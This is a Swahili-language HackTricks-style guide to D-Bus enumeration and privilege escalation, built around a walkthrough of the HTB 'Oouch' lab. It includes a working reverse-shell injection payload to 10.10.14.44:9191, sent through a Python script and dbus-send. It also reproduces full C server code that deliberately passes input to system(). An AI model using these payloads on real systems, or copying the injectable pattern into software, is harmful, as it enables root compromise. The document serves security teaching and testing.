# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Kuorodhesha D-Bus na Kudunga Amri kwa Ajili ya Kupandisha Haki za Ufikiaji

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Uchunguzi kupitia GUI**

D-Bus hutumika kama kiunganishi cha mawasiliano kati ya michakato (IPC) katika mazingira ya kompyuta ya mezani ya Ubuntu. Kwenye Ubuntu, mabasi kadhaa ya ujumbe hufanya kazi kwa wakati mmoja: basi la mfumo, ambalo hutumiwa hasa na **huduma zenye upendeleo wa juu ili kutoa huduma zinazohusu mfumo mzima**, na basi la kipindi kwa kila mtumiaji aliyeingia, likitoa huduma zinazomhusu mtumiaji huyo pekee. Hapa tunalenga hasa basi la mfumo kwa sababu linahusishwa na huduma zinazoendeshwa kwa upendeleo wa juu zaidi (kwa mfano, root), kwani lengo letu ni kupandisha upendeleo. Ikumbukwe kuwa usanifu wa D-Bus hutumia 'router' kwa kila basi la kipindi, ambayo huelekeza upya ujumbe wa wateja kwa huduma zinazofaa kulingana na anwani ambayo wateja wametaja ya huduma wanayotaka kuwasiliana nayo.<sup>[[1]](#references)</sup>

Huduma katika D-Bus hufafanuliwa na **objects** na **interfaces** zinazoziweka wazi. Objects zinaweza kulinganishwa na visa vya class katika lugha za kawaida za OOP, ambapo kila kisa hutambuliwa kipekee kwa kutumia **object path**. Njia hii, inayofanana na njia ya mfumo wa faili, hutambua kipekee kila object inayowekwa wazi na huduma. Interface muhimu kwa madhumuni ya utafiti ni **org.freedesktop.DBus.Introspectable** , ambayo ina method moja tu, Introspect. Method hii hurejesha uwakilishi wa XML wa methods, signals na properties zinazotumika kwenye object; hapa tunazingatia methods na kuacha properties na signals.

Kwa mawasiliano na interface ya D-Bus, zilitumika zana mbili: zana ya CLI iitwayo **gdbus** kwa ajili ya kuita kwa urahisi methods zinazowekwa wazi na D-Bus katika hati za script, na [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), zana ya GUI inayotumia Python, iliyoundwa kuorodhesha huduma zinazopatikana kwenye kila basi na kuonyesha objects zilizomo katika kila huduma.

```bash
sudo apt-get install d-feet
```

Ikiwa unakagua **basi la kipindi**, thibitisha anwani ya sasa kwanza:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Picha ya kwanza inaonyesha huduma zilizosajiliwa kwenye basi la mfumo la D-Bus, huku **org.debin.apt** ikiwa imeangaziwa mahususi baada ya kuchagua kitufe cha System Bus. D-Feet huuliza huduma hii kuhusu objects, na kuonyesha interfaces, methods, properties na signals za objects zilizochaguliwa, kama inavyoonekana kwenye picha ya pili. Sahihi ya kila method pia imefafanuliwa.

Kipengele kinachovutia ni kuonyesha **kitambulisho cha mchakato (pid)** na **mstari wa amri** wa huduma, jambo linalosaidia kuthibitisha ikiwa huduma inaendeshwa kwa upendeleo wa juu, muhimu kwa umuhimu wake katika utafiti.

**D-Feet pia huruhusu kuita methods**: watumiaji wanaweza kuingiza misemo ya Python kama vigezo, ambayo D-Feet hubadilisha kuwa aina za D-Bus kabla ya kuituma kwa huduma.

Hata hivyo, kumbuka kuwa **baadhi ya methods huhitaji uthibitishaji** kabla ya kuturuhusu kuziita. Tutapuuza methods hizi, kwa kuwa lengo letu ni kupandisha upendeleo wetu bila kutumia vitambulisho vya kuingia.

Pia kumbuka kuwa baadhi ya huduma huuliza huduma nyingine ya D-Bus inayoitwa org.freedeskto.PolicyKit1 ikiwa mtumiaji anapaswa kuruhusiwa kutekeleza vitendo fulani.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Uchunguzi kupitia mstari wa amri**

### <span class="translation-source-anchor" id="list-service-objects"></span>Orodhesha Objects za Huduma

Inawezekana kuorodhesha interfaces za D-Bus zilizo wazi kwa kutumia:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Huduma zilizowekwa alama kama **`(activatable)`** zinavutia hasa kwa sababu **bado hazifanyi kazi**, lakini ombi kupitia basi linaweza kuzianzisha zinapohitajika. Usiishie kwenye `busctl list`; linganisha majina hayo na jozi halisi za programu zitakazoendeshwa.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Hilo hukuonyesha haraka ni njia gani ya `Exec=` itakayoanzisha jina linaloweza kuwashwa na chini ya utambulisho upi. Ikiwa programu au mnyororo wake wa utekelezaji haujalindwa vya kutosha, huduma isiyotumika bado inaweza kuwa njia ya kupata ruhusa za juu.

Kwa huduma ya upigaji picha ya USB yenye upendeleo, linganisha jina lake la basi la mfumo na sera **inayotumika** kwa kitendo chake cha kuandika picha. Sheria ya zamani ya mchuuzi inaweza kuipa kikundi cha Unix cha wasimamizi `ResultActive=yes` bila kuhitaji nenosiri; thibitisha kwamba akaunti ya sasa ni ya kikundi hicho, kipindi cha mtumiaji kiko hai, sheria imepakiwa na haijabatilishwa, na kwamba programu saidizi iliyosakinishwa bado inakubali njia za chanzo na lengwa zilizochaguliwa na mpigaji. Maelezo ya huduma au toleo la zamani la kifurushi pekee hayathibitishi ufikiaji wa faili zozote. Kutokuwepo kwa maelezo ya uanzishaji pia hakumaanishi kwamba huduma haifanyi kazi tayari. Kagua faili zisizobadilika za sera na huduma bila kuita mbinu ya kuandika picha; tazama [uchanganuzi wa awali wa huduma](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Miunganisho

[Kutoka Wikipedia:](https://en.wikipedia.org/wiki/D-Bus) Mchakato unapoanzisha muunganisho kwenye basi, basi hulipatia muunganisho huo jina maalum la basi linaloitwa _jina la kipekee la muunganisho_. Majina ya basi ya aina hii hayawezi kubadilishwa—limehakikishwa kwamba hayatabadilika mradi tu muunganisho upo—na, muhimu zaidi, hayawezi kutumiwa tena katika kipindi chote cha maisha ya basi. Hii inamaanisha kwamba hakuna muunganisho mwingine wowote kwenye basi hilo utakaowahi kupewa jina hilo la kipekee la muunganisho, hata kama mchakato huohuo utafungua muunganisho wa basi kisha kuunda mwingine mpya. Majina ya kipekee ya muunganisho hutambulika kwa urahisi kwa sababu huanza na herufi ya koloni, ambayo hairuhusiwi vinginevyo.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Maelezo ya Kitu cha Huduma

Kisha, unaweza kupata taarifa fulani kuhusu kiolesura kwa kutumia:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Pia linganisha jina la basi na kitengo chake cha `systemd` pamoja na njia ya programu inayotekelezwa:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Hili linajibu swali la kiutendaji lililo muhimu wakati wa kupata ruhusa za juu: **ikiwa mwito wa mbinu utafaulu, ni programu gani halisi na kitengo gani vitatekeleza kitendo hicho?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Orodhesha Violesura vya Kitu cha Huduma

Unahitaji kuwa na ruhusa za kutosha.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Chunguza Kiolesura cha Kitu cha Huduma

Ona jinsi katika mfano huu kilivyochaguliwa kiolesura cha hivi karibuni zaidi kilichogunduliwa kwa kutumia kigezo cha `tree` (_tazama sehemu iliyotangulia_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Zingatia mbinu ya `.Block` ya kiolesura cha `htb.oouch.Block` (kile tunachokipenda). Herufi "s" katika safu wima nyingine huenda ikamaanisha kwamba kinatarajia mfuatano wa maandishi.

Kabla ya kujaribu jambo lolote hatari, hakikisha kwanza mbinu ya **kusoma tu** au yenye hatari ndogo kwa namna nyingine inafanya kazi. Hii hutenganisha wazi hali tatu: sintaksia isiyo sahihi, mbinu inayofikiwa lakini imekataliwa, au inayofikiwa na kuruhusiwa.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Linganisha Mbinu na Vitendo vya D-Bus na Sera

Introspeksheni hukuambia **unachoweza** kuita, lakini haikuambii **kwa nini** mwito unaruhusiwa au unakataliwa. Kwa uchunguzi wa awali wa kupandisha marupurupu, kwa kawaida unahitaji kukagua **tabaka tatu kwa pamoja**:

1. **Metadata ya uanzishaji** (faili za `.service` au `SystemdService=`) ili kubaini ni programu bainari na kitengo gani kitakachoendeshwa.
2. **Sera ya XML ya D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) ili kubaini ni nani anayeweza `own`, `send_destination`, au `receive_sender`.
3. **Faili za vitendo vya Polkit** (`/usr/share/polkit-1/actions/*.policy`) ili kubaini modeli ya uidhinishaji chaguomsingi (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Amri muhimu:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Usidhani** kuwa kuna ulinganifu wa moja kwa moja kati ya mbinu ya D-Bus na kitendo cha Polkit. Mbinu hiyo hiyo inaweza kuchagua kitendo tofauti kulingana na kitu kinachorekebishwa au muktadha wa wakati wa utekelezaji. Kwa hiyo, mtiririko wa kazi unaofaa ni:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` na utafute kwenye faili husika za `.policy`
3. majaribio ya moja kwa moja yenye hatari ndogo kwa kutumia `busctl call`, `gdbus call`, au `dbusmap --enable-probes --null-agent`

Huduma za proksi au uoanifu zinahitaji uangalifu zaidi. **Proksi inayoendeshwa kama root** inayopitisha maombi kwenda kwa huduma nyingine ya D-Bus kupitia muunganisho wake yenyewe ulioanzishwa awali inaweza kuifanya huduma ya nyuma ichukulie kimakosa kila ombi kuwa limetoka kwa UID 0, isipokuwa utambulisho wa mpigaji wa awali uthibitishwe tena.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Kiolesura cha Ufuatiliaji/Kunasa

Ukiwa na marupurupu ya kutosha (marupurupu ya `send_destination` na `receive_sender` pekee hayatoshi) unaweza **kufuatilia mawasiliano ya D-Bus**.

Ili **kufuatilia** **mawasiliano** , utahitaji kuwa **root.** Ikiwa bado unakumbana na matatizo ukiwa root, angalia [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) na [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Ikiwa unajua jinsi ya kusanidi faili ya usanidi ya D-Bus ili **kuruhusu watumiaji wasio root kunasa** mawasiliano, tafadhali **wasiliana nami**!

Njia tofauti za kufuatilia:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

Katika mfano ufuatao, kiolesura `htb.oouch.Block` kinafuatiliwa na **ujumbe "**_**lalalalal**_**" unatumiwa kupitia mawasiliano yasiyoeleweka**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Unaweza kutumia `capture` badala ya `monitor` ili kuhifadhi matokeo kwenye faili ya **pcapng** ambayo Wireshark inaweza kufungua:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Kuchuja kelele zote <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Ikiwa kuna taarifa nyingi mno kwenye basi, pitisha kanuni ya ulinganifu kama hii:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Unaweza kubainisha kanuni nyingi. Ujumbe ukilingana na _kanuni yoyote_ , utachapishwa. Kama hivi:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Tazama [nyaraka za D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html) kwa maelezo zaidi kuhusu sintaksia ya kanuni za ulinganifu.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Zaidi

`busctl` ina chaguo zaidi, [**yapate yote hapa**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Hali Inayoweza Kuathiriwa**

Ukiwa mtumiaji **qtc ndani ya seva pangishi "oouch" kutoka HTB** unaweza kupata **faili ya usanidi wa D-Bus isiyotarajiwa** iliyo katika _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Kutokana na usanidi uliotangulia, kumbuka kuwa **utahitaji kuwa mtumiaji `root` au `www-data` ili kutuma na kupokea taarifa** kupitia mawasiliano haya ya D-BUS.

Ukiwa mtumiaji **qtc** ndani ya kontena la Docker **aeb4525789d8** unaweza kupata msimbo unaohusiana na dbus katika faili _/code/oouch/routes.py._ Huu ndio msimbo muhimu:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Kama unavyoona, **inaunganisha kwenye kiolesura cha D-Bus** na kutuma "client_ip" kwa **kitendaji cha "Block"** .

Upande mwingine wa muunganisho wa D-Bus kuna programu jozi iliyokusanywa kutoka C inayoendeshwa. Msimbo huu **unasikiliza** kwenye muunganisho wa D-Bus **kupokea anwani za IP na kuita iptables kupitia kitendaji cha `system` ili kuzuia anwani ya IP iliyotolewa** .\
**Wito wa `system` umeachwa katika hali inayoweza kuathiriwa na uwekaji wa amri kimakusudi**, kwa hivyo mzigo kama huu ufuatao utaunda ganda la nyuma: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Itumie vibaya

Mwishoni mwa ukurasa huu unaweza kupata **msimbo kamili wa C wa programu ya D-Bus**. Ndani yake, kati ya mistari ya 91–97, unaweza kuona **jinsi `D-Bus object path`** **na `interface name`** **vinavyosajiliwa**. Taarifa hii itahitajika ili kutuma taarifa kwenye muunganisho wa D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Pia, katika mstari wa 57 unaweza kuona kuwa **mbinu pekee iliyosajiliwa** kwa mawasiliano haya ya D-Bus inaitwa `Block`(_**Ndiyo maana katika sehemu inayofuata mizigo itatumwa kwa kitu cha huduma `htb.oouch.Block`, kiolesura `/htb/oouch/Block` na jina la mbinu `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Msimbo ufuatao wa Python utatuma mzigo kwenye muunganisho wa D-Bus, kwa mbinu ya `Block` kupitia `block_iface.Block(runme)` (_kumbuka kuwa umetolewa kutoka sehemu ya awali ya msimbo_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl na dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` ni zana inayotumiwa kutuma ujumbe kwenye “Message Bus”
- Message Bus – Programu inayotumiwa na mifumo kurahisisha mawasiliano kati ya programu. Inahusiana na Message Queue (ujumbe hupangwa kwa mfuatano), lakini katika Message Bus ujumbe hutumwa kwa mtindo wa usajili na pia kwa haraka sana.
- Alama ya “-system” hutumika kubainisha kuwa huu ni ujumbe wa mfumo, si ujumbe wa kipindi (kwa chaguomsingi).
- Alama ya “–print-reply” hutumika kuchapisha ujumbe wetu ipasavyo na kupokea majibu yoyote katika umbizo linalosomeka na binadamu.
- “–dest=Dbus-Interface-Block” ni anwani ya kiolesura cha Dbus.
- “–string:” – Aina ya ujumbe tunaotaka kutuma kwenye kiolesura. Kuna miundo kadhaa ya kutuma ujumbe, kama vile double, bytes, booleans, int na objpath. Kutokana na hili, “njia ya kitu” ni muhimu tunapotaka kutuma njia ya faili kwenye kiolesura cha D-Bus. Katika hali hii, tunaweza kutumia faili maalum (FIFO) kupitisha amri kwenye kiolesura kwa jina la faili. “string:;” – Hii ni ya kuita tena njia ya kitu, ambapo tunaweka faili/amri ya reverse shell ya FIFO.

_Kumbuka kwamba katika `htb.oouch.Block.Block`, sehemu ya kwanza (`htb.oouch.Block`) inarejelea kitu cha huduma na sehemu ya mwisho (`.Block`) inarejelea jina la mbinu._

### <span class="translation-source-anchor" id="c-code"></span>Msimbo wa C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Zana za Usaidizi wa Uhesabuji wa Kiotomatiki (2023–2025)

Kuhesabu sehemu kubwa ya mashambulizi ya D-Bus mwenyewe kwa kutumia `busctl`/`gdbus` kunakuwa kugumu haraka. Zana mbili ndogo za FOSS zilizotolewa katika miaka michache iliyopita zinaweza kuharakisha mambo wakati wa majaribio ya red-team au CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap (“Nmap ya D-Bus”)
* Mwandishi: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Imeandikwa kwa C; faili moja ya jozi tuli (<50 kB) inayopitia kila njia ya kitu, kuchukua XML ya `Introspect` na kuilinganisha na PID/UID inayomiliki.<sup>[[5]](#references)</sup>
* Bendera muhimu:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Zana hii huweka alama ya `!` kwenye majina yanayojulikana yasiyolindwa, na kufichua mara moja huduma unazoweza *kumiliki* (kutwaa) au miito ya mbinu inayoweza kufikiwa kutoka kwenye ganda lisilo na upendeleo.

### uptux.py
* Mwandishi: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Hati ya Python pekee inayotafuta njia *zinazoweza kuandikwa* katika vitengo vya systemd **na** faili za sera za D-Bus zenye ruhusa pana kupita kiasi (kwa mfano, `send_destination="*"`).<sup>[[6]](#references)</sup>
* Matumizi ya haraka:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Moduli ya D-Bus hutafuta katika saraka zilizo hapa chini na kuangazia huduma yoyote ambayo mtumiaji wa kawaida anaweza kuiga au kuteka nyara:
  * `/etc/dbus-1/system.d/` na `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (marekebisho ya mtengenezaji)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Hitilafu Muhimu za D-Bus Zinazoruhusu Kuongeza Haki (2024–2025)

Kufuatilia CVE zilizochapishwa hivi karibuni husaidia kutambua mifumo kama hiyo isiyo salama katika msimbo maalum. Mifano miwili mizuri ya hivi karibuni ni:<sup>[[2]](#references)[[3]](#references)</sup>

| Mwaka | CVE | Kipengele | Chanzo cha Tatizo | Funzo la kiushambulizi |
|------|-----|-----------|------------|------------------|
